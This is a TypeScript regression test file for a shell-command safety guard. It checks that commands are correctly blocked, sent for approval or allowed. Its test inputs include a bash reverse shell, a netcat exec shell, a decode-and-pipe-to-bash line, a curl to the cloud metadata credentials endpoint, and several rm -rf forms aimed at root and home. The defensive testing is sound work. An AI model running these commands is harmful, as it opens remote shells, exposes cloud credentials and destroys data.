/**
 * R42（hermes 2b3c112b 对齐）护栏地板回归测试。
 *
 * 覆盖 10 类实测缺陷：
 *  1. 引号/heredoc/注释内的数据不再触发不可审批硬线（误拦族）；
 *  2. 硬线 + dangerous 叠加时仍恒为 block（此前 hardlineReason 被丢弃 → fail-open）；
 *  3. 引号包裹的 rm 选项 `rm "-rf" /`；
 *  4. rm 根路径塌缩拼写 `//`、`/.`、`"${HOME}"`；
 *  5. 家目录**子目录**不再三档硬拒（hermes patterns.py:200 边界）；
 *  6. 命令位置 brace 展开 `{rm,-rf,/}`；
 *  7. 程序路径拼写 `/sbin/reboot` 命中硬线，`echo reboot` / `reboot.txt` 不命中；
 *  8. `sudo -S` 选项感知（`-ES`、`--stdin`、`sudoedit -S`），散文不触发；
 *  9. `git push --force` 升为 critical 审批；`curl …; bash` 不再假审批；
 * 10. hermes DANGEROUS 高危族（反向 shell / 解码管道 / IMDS / find -delete）进审批层。
 */
import { describe, expect, it } from "vitest";
import { assessShellCommand, shellVisibleText } from "./shell-command-risk";
import { checkHardline } from "./command-guard";
import { decideShellCommand, type SecurityPolicy } from "./security-level";

const POLICY: Record<"normal" | "strict" | "risky", SecurityPolicy> = {
  normal: { shell: { blockAtOrAbove: "high", approveAtOrAbove: "critical" } } as SecurityPolicy,
  strict: { shell: { blockAtOrAbove: "critical", approveAtOrAbove: "caution" } } as SecurityPolicy,
  risky: { shell: { blockAtOrAbove: "high", approveAtOrAbove: "high" } } as SecurityPolicy,
};

const decide = (cmd: string): string[] => {
  const a = assessShellCommand(cmd);
  return ["normal", "strict", "risky"].map((k) => decideShellCommand(POLICY[k as keyof typeof POLICY], a));
};

describe("R42 引号/heredoc 数据不再触发硬线（缺陷 1）", () => {
  it.each([
    'echo "a; reboot"',
    'git commit -m "fix; shutdown"',
    'echo "source code; reboot"',
    'python3 -c "print(1)\nreboot"',
    "cat <<'EOF'\nreboot\nEOF",
    'echo "$\'a;reboot\'"',
  ])("%s 不硬拦", (cmd) => {
    const a = assessShellCommand(cmd);
    expect(a.hardlineReason).toBeUndefined();
    expect(a.level).not.toBe("blocked");
  });

  it("真实载体载荷仍硬拦：sh -c / flock / bash -c", () => {
    for (const cmd of ['sh -c "reboot"', "flock /tmp/x shutdown", 'bash -c "rm -rf /"']) {
      expect(checkHardline(cmd).blocked).toBe(true);
    }
  });
});

describe("R42 硬线 + dangerous 叠加仍 block（缺陷 2）", () => {
  it("kill -1 叠加 sudo -S 不回退为可审批", () => {
    for (const cmd of ['kill -1; echo "sudo -S"', "kill -1 # sudo -S", "kill -1; sudo -S id"]) {
      const a = assessShellCommand(cmd);
      expect(a.hardlineReason).toBeTruthy();
      expect(decide(cmd)).toEqual(["block", "block", "block"]);
    }
  });
});

describe("R42 rm 拼写缺口（缺陷 3/4）", () => {
  it.each(['rm "-rf" /', "rm '-rf' /", 'rm "-rf" /etc', 'rm "-rf" ~', 'rm "-rf" "-f" /', 'rm -rf "${HOME}"', 'rm -rf "${HOME}/"', "rm -rf /.", "rm -rf /./", "rm -rf //"])(
    "%s 三档硬拦",
    (cmd) => expect(decide(cmd)).toEqual(["block", "block", "block"])
  );
});

describe("R42 家目录子目录不再三档硬拒（缺陷 5）", () => {
  it.each(["rm -rf ~/Downloads", "rm -rf ~/.cache/pip", 'rm -rf "$HOME"/Downloads', "rm -rf $HOME/build"])(
    "%s 不硬拦",
    (cmd) => {
      const a = assessShellCommand(cmd);
      expect(a.hardlineReason).toBeUndefined();
      expect(a.rule).not.toBe("rm_rf_home");
    }
  );
  it("家目录本体仍硬拦", () => {
    for (const cmd of ["rm -rf ~", "rm -rf $HOME", "rm -rf ~/", "rm -rf ${HOME}"]) {
      expect(decide(cmd)).toEqual(["block", "block", "block"]);
    }
  });
});

describe("R42 命令位置 brace 展开（缺陷 6）", () => {
  it('bash -c "{rm,-rf,/}" 三档硬拦', () => {
    expect(decide('bash -c "{rm,-rf,/}"')).toEqual(["block", "block", "block"]);
    expect(decide('bash -c "{rm,-rf,/etc}"')).toEqual(["block", "block", "block"]);
  });
});

describe("R42 命令位置锚定双向修正（缺陷 7）", () => {
  it.each(["/sbin/reboot", "/usr/sbin/reboot", "/sbin/shutdown -h now"])("%s 硬拦", (cmd) => {
    expect(decide(cmd)).toEqual(["block", "block", "block"]);
  });
  it.each(["echo reboot", "man reboot", "cat reboot.txt", "ls shutdown.log", "git log --grep=reboot", 'echo "rm -rf /"', "sudo -l reboot"])(
    "%s 不触发硬线",
    (cmd) => expect(assessShellCommand(cmd).hardlineReason).toBeUndefined()
  );
});

describe("R42 sudo -S 选项感知（缺陷 8）", () => {
  it.each(["sudo -ES id", "sudo --stdin id", "echo x | sudo -u root -S id", "sudoedit -S /etc/hosts"])(
    "%s 进审批层",
    (cmd) => {
      const a = assessShellCommand(cmd);
      expect(a.level).toBe("critical");
      expect(decide(cmd)[0]).toBe("approve");
    }
  );
  it('echo "sudo -S" 是数据，不审批', () => {
    expect(assessShellCommand('echo "sudo -S"').level).toBe("safe");
  });
});

describe("R42 git force push / 下载执行（缺陷 9）", () => {
  it.each(["git push --force origin main", "git push -f", "git push -qf origin main"])("%s 需审批", (cmd) => {
    const a = assessShellCommand(cmd);
    expect(a.rule).toBe("git_force_push");
    expect(a.level).toBe("critical");
  });
  it("普通 git push 仍是 caution", () => {
    expect(assessShellCommand("git push").rule).toBe("git_destructive");
  });
  it("curl 落盘后执行无关脚本不假审批", () => {
    expect(assessShellCommand("curl url -o page.html; bash local.sh").rule).not.toBe("remote_pipe_exec");
  });
});

describe("R42 hermes DANGEROUS 高危族进审批层（缺陷 10）", () => {
  it.each([
    ["bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "reverse_shell"],
    ["nc -e /bin/sh 1.2.3.4 4444", "netcat_exec"],
    ["base64 -d payload.b64 | bash", "decode_pipe_shell"],
    ["curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/", "imds_access"],
    ['find . -name "*.tmp" -delete', "find_delete"],
  ])("%s → %s", (cmd, rule) => {
    const a = assessShellCommand(cmd);
    expect(a.rule).toBe(rule);
    expect(decide(cmd)[0]).toBe("approve");
  });
});

describe("R42 shellVisibleText 仍保留引号数据掩码", () => {
  it("引号内 rm 文本仍是数据", () => {
    expect(shellVisibleText('echo "rm -rf /"')).not.toMatch(/\brm\s+-rf\s+\//);
  });
});
